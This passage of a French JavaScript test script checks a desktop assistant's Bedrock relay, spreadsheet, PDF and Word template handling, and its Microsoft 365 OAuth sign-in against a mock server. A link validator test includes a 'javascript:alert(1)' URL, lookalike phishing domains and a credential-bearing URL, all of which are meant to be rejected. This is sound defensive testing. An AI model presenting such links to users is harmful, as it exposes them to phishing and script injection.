      const garde = {}; ['HOME', 'USERPROFILE', 'AWS_BEARER_TOKEN_BEDROCK', 'AWS_REGION', 'AWS_DEFAULT_REGION', 'AWS_PROFILE', 'AWS_ACCESS_KEY_ID', 'AWS_SECRET_ACCESS_KEY', 'AWS_SESSION_TOKEN', 'AWS_WEB_IDENTITY_TOKEN_FILE', 'AWS_CONTAINER_CREDENTIALS_RELATIVE_URI', 'AWS_CONTAINER_CREDENTIALS_FULL_URI', 'BLUE_IA_SERVICE', 'BLUE_IA_REGION', 'BLUE_IA_URL', 'BLUE_IA_MODELES', 'BLUE_IA_PROFIL', 'BLUE_IA_EFFORT'].forEach(k => { garde[k] = process.env[k]; delete process.env[k]; });
      process.env.HOME = maison; process.env.USERPROFILE = maison;
      const demander = messages => new Promise(ok => R.relais(JSON.stringify({ messages: messages, json: true }), (code, o) => ok(Object.assign({ code: code }, o)), () => {}));
      const MSG = [{ role: 'system', content: 'Tu es Blue. Réponds en JSON.' }, { role: 'assistant', content: 'ignoré' }, { role: 'user', content: '<demande>bonjour</demande>' }];
      try {
        /* le réglage : une région (ou l'adresse d'une passerelle, en https hors du poste), un modèle au préfixe « anthropic. » */
        let sansRegion = '', dehors = ''; try { R.regler({ service: 'bedrock', sdk: sdk }); } catch (e) { sansRegion = e.message; } try { R.regler({ service: 'bedrock', region: 'eu-west-3', url: 'http://ailleurs.exemple/anthropic', sdk: sdk }); } catch (e) { dehors = e.message; }
        const nu = R.regler({ service: 'bedrock', region: 'eu-west-3', sdk: sdk }), sansRien = await demander(MSG);
        process.env.AWS_BEARER_TOKEN_BEDROCK = 'jeton-bedrock';
        const pretJeton = R.etat().pret; R.regler({ service: 'bedrock', region: 'eu-west-3', url: adresse, modeles: ['claude-opus-5-5', 'anthropic.claude-opus-4-8'], sdk: sdk });
        claude.scenario = () => [{ type: 'text', text: '{"reponse":"D\'accord.","choix":0}' }];
        const n0 = claude.requetes.length, a = await demander(MSG), q = claude.requetes[n0] || { corps: {}, chemin: '' }, c = q.corps;
        chk(/aucune région/.test(sansRegion) && /https obligatoire/.test(dehors) && nu.service === 'bedrock-mantle.eu-west-3.api.aws' && nu.modeles.join() === 'anthropic.claude-opus-5-5' && nu.pret === false && sansRien.code === 503 && sansRien.erreur === 'aucune clé' && pretJeton === true
          && a.code === 200 && a.texte === '{"reponse":"D\'accord.","choix":0}' && a.modele === 'anthropic.claude-opus-5-5' && claude.requetes.length === n0 + 1 && /^\/anthropic\/v1\/messages/.test(q.chemin) && q.cle === 'jeton-bedrock'
          && c.model === 'anthropic.claude-opus-5-5' && c.max_tokens === 4096 && c.temperature === undefined && c.fallbacks === undefined && (c.output_config || {}).effort === 'low'
          && Array.isArray(c.system) && c.system.length === 1 && c.system[0].text === MSG[0].content && JSON.stringify(c.system[0].cache_control) === '{"type":"ephemeral"}' && JSON.stringify(c.messages) === JSON.stringify([{ role: 'user', content: MSG[2].content }]),
          'le relais sur Amazon Bedrock : sans région il refuse de se régler, sans identité AWS il n\'est pas prêt et rien ne part ; avec un jeton, l\'API Messages de Bedrock (/anthropic/v1/messages) par le SDK, le modèle au préfixe « anthropic. », le prompt système à part (avec son point de cache), l\'effort « low », sans température',
          { sansRegion, dehors, nu, sansRien, pretJeton, a, chemin: q.chemin, cle: q.cle, modele: c.model, max: c.max_tokens, effort: c.output_config, systeme: c.system, messages: c.messages });
        /* un modèle qui refuse la demande, ou que l'identité n'ouvre pas, laisse la place au suivant ; les pannes se disent avec les mots du relais */
        claude.refus = m => m === 'anthropic.claude-opus-5-5'; const n1 = claude.requetes.length, b = await demander(MSG), modelesB = claude.requetes.slice(n1).map(x => x.corps.model);
        claude.refus = () => true; const b2 = await demander(MSG); claude.refus = null;
        claude.statut = m => m === 'anthropic.claude-opus-5-5' ? 403 : 0; const d1 = await demander(MSG);
        claude.statut = () => 401; const d2 = await demander(MSG);
        claude.statut = () => 429; const d3 = await demander(MSG);
        claude.statut = () => 503; const d4 = await demander(MSG); claude.statut = null;
        /* le jeton du fichier ~/.blue/bedrock.cle, quand la variable n'y est pas : le client suit */
        delete process.env.AWS_BEARER_TOKEN_BEDROCK; fs.mkdirSync(path.join(maison, '.blue')); fs.writeFileSync(path.join(maison, '.blue', 'bedrock.cle'), 'jeton-du-fichier\n');
        const n2 = claude.requetes.length, f1 = await demander(MSG), cleF = (claude.requetes[n2] || {}).cle;
        chk(b.code === 200 && b.modele === 'anthropic.claude-opus-4-8' && modelesB.join() === 'anthropic.claude-opus-5-5,anthropic.claude-opus-4-8' && b2.code === 502 && b2.erreur === 'demande refusée par le modèle'
          && d1.code === 200 && d1.modele === 'anthropic.claude-opus-4-8' && d2.code === 401 && d2.erreur === 'clé refusée' && d3.code === 429 && d3.erreur === 'quota atteint' && d4.code === 502 && d4.erreur === 'service en panne (503)'
          && f1.code === 200 && cleF === 'jeton-du-fichier',
          'sur Bedrock, sans repli côté serveur : un modèle qui refuse la demande, ou que l\'identité n\'ouvre pas (403), laisse la place au suivant de la liste ; une identité refusée (401), un quota (429) et une panne (503) se disent avec les mots du relais ; le jeton se lit aussi dans ~/.blue/bedrock.cle',
          { b, modelesB, b2, d1, d2, d3, d4, f1, cleF });

        /* le pilotage : le même toolset, par le client de Bedrock ; ni repli côté serveur ni budget de tâche ; un refus
           du modèle est rejoué par le SDK sur le modèle de repli, et la tâche y reste */
        const joue = [], ecranFaux = { capturer: async () => ({ media: 'image/jpeg', data: '/9j/AAAA', w: 1280, h: 800 }), agir: async nom => { joue.push(nom); return nom === 'screenshot' ? { image: { media: 'image/jpeg', data: '/9j/BBBB' } } : { texte: 'OK' }; } };
        const tacheB = async (bed, budget) => {
          const n = claude.requetes.length; let res = null;
          claude.scenario = tour => tour === 0 ? [action('b1', 'screenshot'), action('b2', 'left_click', { coordinate: [10, 10] })] : [{ type: 'text', text: 'Fini.' }];
          try { res = await P.piloter({ tache: 'essai sur Bedrock', cle: '', url: '', modele: 'anthropic.claude-opus-5-5', effort: 'medium', budget: budget || 0, bedrock: Object.assign({ region: 'eu-west-3', url: adresse, jeton: 'jeton-bedrock', profil: '', repli: 'anthropic.claude-opus-5' }, bed), ecran: ecranFaux, progres: () => {}, accord: async () => true }); }
          catch (e) { res = { fin: 'exception', texte: String(e && e.message || e) }; } finally { claude.scenario = null; }
          return { res: res, rq: claude.requetes.slice(n) };
        };
        const p1 = await tacheB({}, 50000);
        chk(p1.res.fin === 'fait' && p1.res.actions === 2 && p1.res.captures === 2 && p1.rq.length === 2 && joue.join() === 'screenshot,left_click'
          && p1.rq.every(x => /^\/anthropic\/v1\/messages/.test(x.chemin) && x.cle === 'jeton-bedrock' && x.corps.model === 'anthropic.claude-opus-5-5' && x.corps.fallbacks === undefined && !(x.corps.output_config || {}).task_budget && (x.corps.output_config || {}).effort === 'medium'
            && !/server-side-fallback|task-budgets/.test(x.beta) && /fallback-credit-2026-07-01/.test(x.beta) && (x.corps.tools || []).some(t => t.type === 'computer_toolset_20260801' && !t.name) && (x.corps.tools || []).some(t => t.name === 'demander_accord') && cacheDemande(x.corps)),
          'le pilotage sur Amazon Bedrock : le même toolset et la même boucle par le client de Bedrock (son adresse, son jeton, le modèle au préfixe « anthropic. »), le cache demandé ; ni repli côté serveur ni budget de tâche, même si blue.json en donne un',
          { fin: p1.res.fin, texte: p1.res.texte, actions: p1.res.actions, joue, requetes: p1.rq.map(x => ({ chemin: x.chemin, cle: x.cle, modele: x.corps.model, beta: x.beta, budget: (x.corps.output_config || {}).task_budget, replis: x.corps.fallbacks })) });
        claude.refus = m => m === 'anthropic.claude-opus-5-5'; const p2 = await tacheB({});
        claude.refus = () => true; const p3 = await tacheB({ repli: '' }); claude.refus = null;
        chk(p2.res.fin === 'fait' && p2.res.actions === 2 && p2.rq.map(x => x.corps.model).join() === 'anthropic.claude-opus-5-5,anthropic.claude-opus-5,anthropic.claude-opus-5'
          && p3.res.fin === 'refus' && p3.rq.length === 1 && !/fallback-credit/.test(p3.rq[0].beta),
          'sur Bedrock, un refus du modèle est rejoué par le SDK sur le modèle de repli (pilote.repli), et la tâche y reste jusqu\'à sa fin ; sans repli (« repli »: false), le refus arrête la tâche',
          { avec: { fin: p2.res.fin, texte: p2.res.texte, modeles: p2.rq.map(x => x.corps.model) }, sans: { fin: p3.res.fin, n: p3.rq.length, beta: (p3.rq[0] || {}).beta } });
      } catch (e) { chk(false, 'Claude sur Amazon Bedrock, dans Node seul : ' + String(e && e.message || e).slice(0, 200)); }
      finally {
        claude.scenario = null; claude.refus = null; claude.statut = null;
        Object.keys(garde).forEach(k => { if (garde[k] === undefined) delete process.env[k]; else process.env[k] = garde[k]; });
        try { R.regler(null); } catch (e) { }
        fs.rmSync(maison, { recursive: true, force: true });
      }
    }
    claude.requetes.length = 0;
  }
  console.log('═══ LES TABLEAUX : .CSV ET EXCEL (dans Node seul)');
  {
    let T = null; try { T = require(path.join(__dirname, '..', 'bureau', 'tableur.cjs')); } catch (e) { }
    if (!T) chk(false, 'les tableaux (bureau/tableur.cjs) se chargent');
    else {
      /* un .csv (son séparateur deviné, des guillemets), une colonne trouvée par sa lettre ou son titre, les nombres lus à la française */
      const csv = T.lireCsv('﻿Produit;Montant;Qté\r\nStylos;1 234,50 €;3\r\n"Cahiers; ""grands"" formats";200;10\r\nTotal;;\r\n'), L = csv.feuilles[0].lignes;
      const cM = T.colonne(L, 'montants'), cC = T.colonne(L, 'c'), r = T.calcul(L, cM || { i: 0 });
      /* une lettre est une colonne, même quand un titre commence par elle (« C » n'est pas « Client ») */
      const cLettre = T.colonne([['Date', 'Client', 'Montant'], ['12/11', 'Dupont', 1200]], 'C'), cTitre = T.colonne([['Date', 'Client', 'Montant'], ['12/11', 'Dupont', 1200]], 'client');
      const nombres = ['1 234,50 €', '1,234.50', '12 %', '-3', '1.234,5', '0,5', '1.000.000', '2026-11-13', 'abc', '12/11'].map(T.nombre);
      chk(csv.separateur === ';' && JSON.stringify(L) === JSON.stringify([['Produit', 'Montant', 'Qté'], ['Stylos', '1 234,50 €', '3'], ['Cahiers; "grands" formats', '200', '10'], ['Total', '', '']])
        && !!cM && cM.i === 1 && cM.titre === 'Montant' && cM.entete === true && !!cC && cC.i === 2 && !!cLettre && cLettre.i === 2 && cLettre.titre === 'Montant' && !!cTitre && cTitre.i === 1 && T.colonne(L, 'inconnue') === null && r.somme === 1434.5 && r.moyenne === 717.25 && r.min === 200 && r.max === 1234.5 && r.nombre === 2 && r.lignes === 3
        && JSON.stringify(nombres) === JSON.stringify([1234.5, 1234.5, 12, -3, 1234.5, 0.5, 1000000, null, null, null]) && T.dire(1434.5) === '1 434,5' && T.lettre(27) === 'AB' && T.rang('AB') === 27,
        'un tableau .csv : le séparateur deviné, les guillemets, une colonne trouvée par son titre (au pluriel près) ou sa lettre ; son total, sa moyenne, son plus petit et son plus grand, les nombres lus à la française comme à l\'anglaise (une date n\'en est pas un)',
        { sep: csv.separateur, L, cM, cC, r, nombres, dit: T.dire(1434.5) });
      /* un classeur fabriqué (un zip aux pièces bien formées), relu à l'identique ; une ligne ajoutée à un classeur
         existant sans toucher au reste (ses autres pièces, à l'identique ; une formule) */
      const x = T.ecrireXlsx(L, { entete: true, feuille: 'Ventes' }), z = dezip(x) || {}, relu = T.lireXlsx(x).feuilles[0];
      const feuille = z['xl/worksheets/sheet1.xml'] || '';
      const avecFormule = Buffer.from(zip([['[Content_Types].xml', z['[Content_Types].xml'] || ''], ['_rels/.rels', z['_rels/.rels'] || ''], ['xl/workbook.xml', z['xl/workbook.xml'] || ''], ['xl/_rels/workbook.xml.rels', z['xl/_rels/workbook.xml.rels'] || ''], ['xl/styles.xml', z['xl/styles.xml'] || '', true],
        ['xl/worksheets/sheet1.xml', feuille.replace('</row></sheetData>', '<c r="D4"><f>SUM(B2:B3)</f><v>1434.5</v></c></row></sheetData>'), true]]));
      let aj = { ligne: 0, fichier: Buffer.alloc(0) }, relu2 = [], z2 = {}; try { aj = T.ajouterLigne(avecFormule, ['14/11', 'Martin & fils', '1 800,50']); z2 = dezip(aj.fichier) || {}; relu2 = T.lireXlsx(aj.fichier).feuilles[0].lignes; } catch (e) { relu2 = [String(e && e.message || e)]; }
      let macros = ''; try { T.ajouterLigne(Buffer.from(zip([['xl/vbaProject.bin', 'x'], ['xl/workbook.xml', '<workbook/>']])), ['a']); } catch (e) { macros = e.message; }
      let abime = ''; try { T.lireXlsx(Buffer.from('pas un zip')); } catch (e) { abime = e.message; }
      chk(Object.keys(z).length === 6 && Object.keys(z).every(k => bienForme(z[k])) && /<pane ySplit="1"/.test(feuille) && /<c r="A1" t="inlineStr" s="1">/.test(feuille) && /<c r="B2"><v>1234\.5<\/v><\/c>/.test(feuille)
        && relu.nom === 'Ventes' && JSON.stringify(relu.lignes) === JSON.stringify([['Produit', 'Montant', 'Qté'], ['Stylos', 1234.5, 3], ['Cahiers; "grands" formats', 200, 10], ['Total']])
        && aj.ligne === 5 && JSON.stringify(relu2[4]) === JSON.stringify(['14/11', 'Martin & fils', 1800.5]) && relu2.length === 5 && /<f>SUM\(B2:B3\)<\/f>/.test(z2['xl/worksheets/sheet1.xml'] || '') && z2['xl/styles.xml'] === z['xl/styles.xml'] && z2['xl/workbook.xml'] === z['xl/workbook.xml'] && bienForme(z2['xl/worksheets/sheet1.xml'] || '')
        && /macros/.test(macros) && /pas un classeur Excel lisible/.test(abime),
        'un classeur Excel fabriqué sur le poste (ses pièces bien formées, les titres en gras et figés, les nombres en nombres) se relit à l\'identique ; une ligne ajoutée à un classeur existant ne touche à rien d\'autre (sa formule, ses styles) ; un classeur à macros n\'est pas modifié, un fichier qui n\'en est pas un est dit',
        { pieces: Object.keys(z), relu, ligne: aj.ligne, relu2, macros, abime });
    }
  }
  console.log('═══ LES PDF, ET LES MODÈLES (dans Node seul)');
  {
    let P = null, M = null, O = null, L = null; try { P = require(path.join(__dirname, '..', 'bureau', 'pdf.cjs')); M = require(path.join(__dirname, '..', 'bureau', 'modeles.cjs')); O = require(path.join(__dirname, '..', 'bureau', 'office.cjs')); L = require(require.resolve('pdf-lib', { paths: [path.join(__dirname, '..', 'bureau')] })); } catch (e) { }
    if (!P || !M || !O || !L) chk(false, 'les PDF (bureau/pdf.cjs) et les modèles (bureau/modeles.cjs) se chargent', { pdf: !!P, modeles: !!M, lib: !!L });
    else {
      try {
        /* fusionner, extraire des pages (dites en clair), réunir des images, refuser ce qui n'est pas un PDF */
        const faire = async n => { const d = await L.PDFDocument.create(); for (let i = 0; i < n; i++) d.addPage([200 + i, 300]); return Buffer.from(await d.save()); };
        const a = await faire(3), b = await faire(2), fu = await P.fusionner([{ nom: 'a.pdf', donnees: a }, { nom: 'b.pdf', donnees: b }]), ex = await P.extraire(fu.fichier, 'f.pdf', 'les pages 2 à 3 et la dernière');
        const png = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==', 'base64'), im = await P.images([{ nom: 'a.png', donnees: png }, { nom: 'b.png', donnees: png }]);
        let pasPdf = '', aucune = '', unSeul = ''; try { await P.pages(Buffer.from('pas un pdf'), 'x.pdf'); } catch (e) { pasPdf = e.message; } try { await P.extraire(a, 'a.pdf', 'la page 9'); } catch (e) { aucune = e.message; } try { await P.fusionner([{ nom: 'a.pdf', donnees: a }]); } catch (e) { unSeul = e.message; }
        let sansLogiciel = ''; try { await P.depuisDocument(path.join(os.tmpdir(), 'rien.docx'), true); } catch (e) { sansLogiciel = e.message; }
        chk(fu.pages === 5 && await P.pages(fu.fichier, 'f') === 5 && JSON.stringify(ex.pages) === '[2,3,5]' && await P.pages(ex.fichier, 'e') === 3 && im.pages === 2 && await P.pages(im.fichier, 'i') === 2
          && JSON.stringify([P.pagesDites('1, 3 et 7-9', 8), P.pagesDites('5 à 2', 10), P.pagesDites('rien', 4)]) === '[[1,3,7,8],[2,3,4,5],[]]'
          && /n'est pas un PDF que je sache lire/.test(pasPdf) && /a 3 pages ; dites lesquelles garder/.test(aucune) && /au moins deux PDF/.test(unSeul) && /il faut LibreOffice/.test(sansLogiciel),
          'les PDF : deux PDF fusionnés gardent toutes leurs pages, dans l\'ordre ; des pages s\'extraient, dites en clair (« 2 à 3 et la dernière ») ; des images font un PDF, une par page ; ce qui n\'est pas un PDF, une page qui n\'existe pas, un seul fichier à fusionner, aucun logiciel pour convertir : dits simplement',
          { fusion: fu.pages, extrait: ex.pages, images: im.pages, pasPdf, aucune, unSeul, sansLogiciel });
        /* un modèle Word : ses champs lus (une fois chacun, un champ coupé en deux morceaux compris), remplis sans
           toucher au reste ; un champ sans valeur reste tel quel et il est dit */
        const brut = O.docx(O.plan('# Devis\n\nClient : {{client}}\n\nRéférence : {{référence}} du {{ date }}\n\nPour {{client}}, montant : {{montant}} euros.'), {}), pieces = dezip(brut) || {};
        const coupe = Buffer.from(zip(Object.keys(pieces).map(k => [k, k === 'word/document.xml' ? pieces[k].replace('{{référence}}', '{{réf</w:t></w:r><w:r><w:t>érence}}') : pieces[k], true])));
        const champs = M.champs(coupe), r = M.remplir(coupe, { Client: 'Dupont & fils', DATE: '13 novembre 2026', reference: 'D-2026-014' }), z = dezip(r.fichier) || {}, doc = z['word/document.xml'] || '';
        chk(/\{\{réf<\/w:t>/.test(dezip(coupe)['word/document.xml']) && JSON.stringify(champs) === JSON.stringify(['client', 'référence', 'date', 'montant']) && JSON.stringify(r.remplis) === JSON.stringify(['client', 'reference', 'date']) && JSON.stringify(r.restants) === JSON.stringify(['montant'])
          && bienForme(doc) && /Client : Dupont &amp; fils/.test(doc) && /Référence : D-2026-014 du 13 novembre 2026/.test(doc.replace(/<[^>]+>/g, '')) && /Pour Dupont &amp; fils, montant : \{\{montant\}\} euros\./.test(doc) && z['word/styles.xml'] === pieces['word/styles.xml'] && Object.keys(z).length === Object.keys(pieces).length,
          'un modèle Word : ses champs {{…}} se lisent une fois chacun, même coupés en deux morceaux par Word ; remplis (les noms comparés sans accent ni casse), le reste du document est gardé tel quel ; un champ sans valeur reste, et il est dit',
          { champs, remplis: r.remplis, restants: r.restants, texte: doc.replace(/<[^>]+>/g, ' ').replace(/\s+/g, ' ').slice(0, 200) });
      } catch (e) { chk(false, 'les PDF et les modèles, dans Node seul : ' + String(e && e.message || e).slice(0, 200)); }
    }
  }
  console.log('═══ MICROSOFT 365 : LA CONNEXION ET GRAPH (dans Node seul)');
  {
    let M = null, A = null; try { M = require(path.join(__dirname, '..', 'bureau', 'microsoft.cjs')); A = require(path.join(__dirname, '..', 'bureau', 'agenda.cjs')); } catch (e) { }
    if (!M || !A || typeof A.lienReunion !== 'function') chk(false, 'la connexion à Microsoft 365 (bureau/microsoft.cjs) se charge', { microsoft: !!M, agenda: !!(A && A.lienReunion) });
    else {
      /* le réglage : l'identifiant de l'application (un GUID), le locataire ; ce qui n'en a pas la forme n'est pas un réglage */
      const R = M.reglage({ client: MS_CLIENT.toUpperCase(), locataire: 'Exemple.onmicrosoft.com' });
      const refus = [null, {}, { client: 'pas-un-guid' }, { client: MS_CLIENT, locataire: 'https://ailleurs.exemple/x' }, { client: MS_CLIENT, locataire: '../common' }].map(o => M.reglage(o));
      const p = M.pkce(), u = new URL(M.adresseConnexion(R, { retour: 'http://localhost:4321', state: 'etat', challenge: p.challenge })), q = u.searchParams;
      chk(!!R && R.client === MS_CLIENT && R.locataire === 'exemple.onmicrosoft.com' && M.reglage({ client: MS_CLIENT }).locataire === 'organizations' && refus.every(x => x === null)
        && u.origin + u.pathname === 'https://login.microsoftonline.com/exemple.onmicrosoft.com/oauth2/v2.0/authorize' && q.get('client_id') === MS_CLIENT && q.get('response_type') === 'code' && q.get('redirect_uri') === 'http://localhost:4321' && q.get('code_challenge_method') === 'S256'
        && q.get('code_challenge') === require('crypto').createHash('sha256').update(p.verifier).digest('base64url') && p.verifier.length >= 43 && q.get('state') === 'etat'
        && q.get('scope') === 'offline_access User.Read Calendars.ReadWrite Mail.ReadWrite Tasks.ReadWrite Contacts.ReadWrite' && !/Mail\.Send/.test(u.href),
        'Microsoft 365, le réglage et la page de connexion : un identifiant d\'application et un locataire bien formés, sinon rien ; l\'adresse de Microsoft, le code d\'autorisation avec PKCE (l\'empreinte du secret, S256), le retour sur le poste, et seulement ce que Blue demande (le calendrier, les brouillons : jamais le droit d\'envoyer)',
        { R, refus, adresse: u.href.slice(0, 200), portee: q.get('scope') });
      /* ce que Graph rend : un rendez-vous (en UTC), un jour entier (une date, minuit sur le poste), un annulé ; le lien
         de réunion seulement vers un service connu ; ce qu'on lui envoie : une réunion Teams, un brouillon */
      const iso = t => new Date(t).toISOString().slice(0, 19) + '.0000000', d1 = new Date(2026, 10, 16, 15, 0).getTime();
      const e1 = M.evenementDe({ subject: ' Revue  de projet ', start: { dateTime: iso(d1), timeZone: 'UTC' }, end: { dateTime: iso(d1 + 36e5), timeZone: 'UTC' }, isAllDay: false, location: { displayName: 'Salle Nord' },
        organizer: { emailAddress: { address: 'chef@exemple.fr' } }, attendees: [{ emailAddress: { address: 'paul@exemple.fr' } }, { emailAddress: { address: 'CHEF@exemple.fr' } }, { emailAddress: { address: 'pas une adresse' } }], onlineMeeting: { joinUrl: 'https://teams.microsoft.com/l/meetup-join/abc' } }, A.lienReunion);
      const e2 = M.evenementDe({ subject: 'Salon', start: { dateTime: '2026-11-17T00:00:00.0000000', timeZone: 'UTC' }, end: { dateTime: '2026-11-19T00:00:00.0000000', timeZone: 'UTC' }, isAllDay: true }, A.lienReunion);
      const e3 = M.evenementDe({ subject: 'Annulée', isCancelled: true, start: { dateTime: iso(d1) }, end: { dateTime: iso(d1) } }, A.lienReunion);
      const e4 = M.evenementDe({ subject: 'Piège', start: { dateTime: iso(d1) }, end: { dateTime: iso(d1 + 18e5) }, onlineMeeting: { joinUrl: 'https://teams.microsoft.com.exemple-pirate.net/l/meetup-join/x' } }, A.lienReunion);
      const cr = M.corpsReunion({ quoi: 'teams', sujet: 'Budget', debut: d1, fin: d1 + 36e5, journee: false, invites: ['paul@exemple.fr'] }), ca = M.corpsReunion({ quoi: 'agenda', sujet: 'Dentiste', debut: d1, fin: d1 + 18e5, journee: false, invites: [] });
      const cb = M.corpsBrouillon({ a: ['paul@exemple.fr'], objet: 'Rapport', corps: 'Bonjour,\nà demain.' }), liens = ['https://outlook.office365.com/owa/?itemid=1', 'http://outlook.office365.com/owa/', 'https://outlook.office365.com.exemple-pirate.net/', 'https://jean:secret@outlook.office.com/', 'javascript:alert(1)'].map(M.lienMicrosoft);
      chk(e1.debut === d1 && e1.fin === d1 + 36e5 && e1.journee === false && e1.titre === 'Revue de projet' && e1.lieu === 'Salle Nord' && e1.invites.join() === 'chef@exemple.fr,paul@exemple.fr' && e1.lien === 'https://teams.microsoft.com/l/meetup-join/abc'
        && e2.journee === true && e2.debut === new Date(2026, 10, 17).getTime() && e2.fin === new Date(2026, 10, 19).getTime() && e3 === null && e4.lien === ''
        && JSON.stringify(cr) === JSON.stringify({ subject: 'Budget', start: { dateTime: new Date(d1).toISOString().slice(0, 19), timeZone: 'UTC' }, end: { dateTime: new Date(d1 + 36e5).toISOString().slice(0, 19), timeZone: 'UTC' }, attendees: [{ emailAddress: { address: 'paul@exemple.fr' }, type: 'required' }], isOnlineMeeting: true, onlineMeetingProvider: 'teamsForBusiness' })
        && ca.isOnlineMeeting === undefined && ca.attendees.length === 0 && cb.subject === 'Rapport' && cb.body.contentType === 'text' && cb.body.content === 'Bonjour,\nà demain.' && cb.toRecipients[0].emailAddress.address === 'paul@exemple.fr'
        && liens[0] === 'https://outlook.office365.com/owa/?itemid=1' && liens.slice(1).every(x => x === ''),
        'ce que Graph rend et reçoit : un rendez-vous lu en UTC (ses invités une fois chacun, son lien Teams), un jour entier comme une date du poste, un annulé écarté, un lien d\'imitation refusé ; une réunion Teams à créer (en ligne, ses invités), un brouillon en texte ; une adresse à ouvrir seulement en https chez Microsoft',
        { e1, e2: e2 && [new Date(e2.debut).toString().slice(0, 21), new Date(e2.fin).toString().slice(0, 21)], e3, e4: e4 && e4.lien, cr, ca, cb, liens });
      /* le compte, contre le faux Microsoft : la connexion (le retour vérifié par son « state », le code échangé avec
         le secret PKCE), le jeton renouvelé quand Graph le refuse, la connexion perdue quand le renouvellement l'est */
      const base = 'http://127.0.0.1:' + fauxMicrosoft.address().port, bases = { login: base + '/login', graph: base + '/graph' };
      let garde = undefined, ouvertes = [];
      const nouveau = (attente) => M.compte({ reglage: R, bases: bases, attente: attente || 0, ouvrir: async url => { ouvertes.push(url); }, garder: t => { garde = t; }, lire: () => garde || null });
      try {
        const c = nouveau(), cx = c.connecter(); await attendre(150);
        const ua = new URL(ouvertes[0] || 'http://rien'), retour = ua.searchParams.get('redirect_uri') || '', etatC = ua.searchParams.get('state') || '';
        ms.challenge = ua.searchParams.get('code_challenge') || '';
        const pendant = c.etat().enCours, faux1 = await obtenir(retour + '/?code=' + ms.code + '&state=' + 'x'.repeat(etatC.length)), ailleurs = await obtenir(retour + '/autre?code=' + ms.code + '&state=' + encodeURIComponent(etatC));
        const bon = await obtenir(retour + '/?code=' + ms.code + '&state=' + encodeURIComponent(etatC)), qui = await borneEssai(cx.fin, 8000), apres = await obtenir(retour + '/?code=' + ms.code + '&state=' + encodeURIComponent(etatC));
        const j0 = ms.jetons[ms.jetons.length - 1] || {}, gardeC = garde ? JSON.parse(garde) : {};
        chk(pendant === true && /^http:\/\/localhost:\d+$/.test(retour) && ua.origin + ua.pathname === base + '/login/exemple.onmicrosoft.com/oauth2/v2.0/authorize' && faux1.statut === 400 && ailleurs.statut === 404 && bon.statut === 200 && /C'est fait/.test(bon.texte) && apres.statut === 0
          && !!qui && qui.nom === 'Awa Koffi' && qui.adresse === 'awa.koffi@exemple.fr' && j0.grant_type === 'authorization_code' && j0.locataire === 'exemple.onmicrosoft.com' && j0.code_verifier && j0.redirect_uri === retour && j0.client_secret === undefined
          && c.etat().connecte === true && c.etat().enCours === false && gardeC.rafraichir === 'renouvellement-' + ms.n && gardeC.client === MS_CLIENT && !/acces-/.test(garde || ''),
          'la connexion : le navigateur s\'ouvre sur la page de Microsoft ; un retour dont le « state » n\'est pas le bon est refusé, un autre chemin aussi ; le bon échange le code avec le secret PKCE (sans secret d\'application), puis le poste cesse d\'écouter ; seul le jeton de renouvellement est donné à garder, jamais celui d\'accès',
          { pendant, retour, faux1: faux1.statut, ailleurs: ailleurs.statut, bon: bon.statut, apres: apres.statut, qui, j0: Object.assign({}, j0, { code_verifier: !!j0.code_verifier }), etat: c.etat(), garde: garde && garde.replace(/renouvellement-\d+/, '…') });
        /* un jeton d'accès que Graph ne veut plus : renouvelé une fois, la demande rejouée ; le calendrier se lit en UTC */
        ms.valide = 'périmé'; const nJ = ms.jetons.length, nD = ms.demandes.length;
        const moi = await borneEssai(c.appel('GET', '/me'), 8000), dm = ms.demandes.slice(nD), renouveles = ms.jetons.slice(nJ).map(x => x.grant_type);
        /* relancé, Blue retrouve la connexion gardée ; un renouvellement refusé (la connexion révoquée) la fait oublier */
        const c2 = nouveau(), repris = c2.etat(); ms.renouv = 'révoqué'; ms.valide = 'périmé';
        const perdu = await borneEssai(c2.appel('GET', '/me'), 8000), oublie = garde;
        /* une connexion jamais terminée s'arrête d'elle-même ; un réglage d'un autre client ne reprend pas ce jeton */
        garde = JSON.stringify({ client: MS_CLIENT, locataire: 'exemple.onmicrosoft.com', rafraichir: 'x', compte: { nom: 'A', adresse: 'a@exemple.fr' } });
        const autre = M.compte({ reglage: M.reglage({ client: '99999999-2222-4333-8444-555555555555' }), bases: bases, ouvrir: async () => {}, garder: () => {}, lire: () => garde }).etat();
        garde = undefined; const c3 = nouveau(300), tard = await borneEssai(c3.connecter().fin, 4000);
        chk(moi && moi.displayName === 'Awa Koffi' && dm.length === 2 && dm[0].jeton !== dm[1].jeton && renouveles.join() === 'refresh_token'
          && repris.connecte === true && repris.compte && repris.compte.nom === 'Awa Koffi' && perdu && /votre connexion à Microsoft a expiré ; reconnectez-vous/.test(perdu.erreur || '') && c2.etat().connecte === false && oublie === null
          && autre.connecte === false && tard && /n'a pas été terminée à temps/.test(tard.erreur || ''),
          'les jetons : un jeton d\'accès refusé par Graph est renouvelé une fois et la demande rejouée ; relancé, Blue retrouve la connexion gardée ; un renouvellement refusé la fait oublier et le dit ; le jeton d\'une autre application n\'est pas repris ; une connexion jamais terminée s\'arrête d\'elle-même',
          { moi, demandes: dm.map(x => x.jeton), renouveles, oublie, repris, perdu, apresPerte: c2.etat(), autre, tard });
      } catch (e) { chk(false, 'Microsoft 365, dans Node seul : ' + String(e && e.message || e).slice(0, 200)); }
      ms.demandes.length = 0; ms.jetons.length = 0; ms.valide = ''; ms.renouv = ''; ms.challenge = '';
    }
  }
  }
  if (ONLY_NODE) { console.log('\n' + ok + ' succès · ' + ko + ' échec(s)'); process.exit(ko ? 1 : 0); }
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'blue-bureau-')), donnees = path.join(tmp, 'donnees'), docs = path.join(tmp, 'Documents'), bureauEssai = path.join(tmp, 'Bureau');
  fs.mkdirSync(donnees); fs.mkdirSync(docs);
  if (ONLY_0A2 || ONLY_0A3) { fs.mkdirSync(path.join(bureauEssai, 'Archives'), { recursive: true }); fs.writeFileSync(path.join(bureauEssai, 'IE NAVALIS.lnk'), 'raccourci factice'); }
  /* le mot d'accueil du premier lancement est déjà passé (la vérification le provoque à la demande) */
  fs.writeFileSync(path.join(donnees, 'accueilli'), 'essai');
  /* les navigateurs offerts une fois aux blue.json d'avant (le 23/11/2026) : déjà fait, sauf dans la partie qui le vérifie */
  fs.writeFileSync(path.join(donnees, 'navigateurs-offerts'), 'essai');
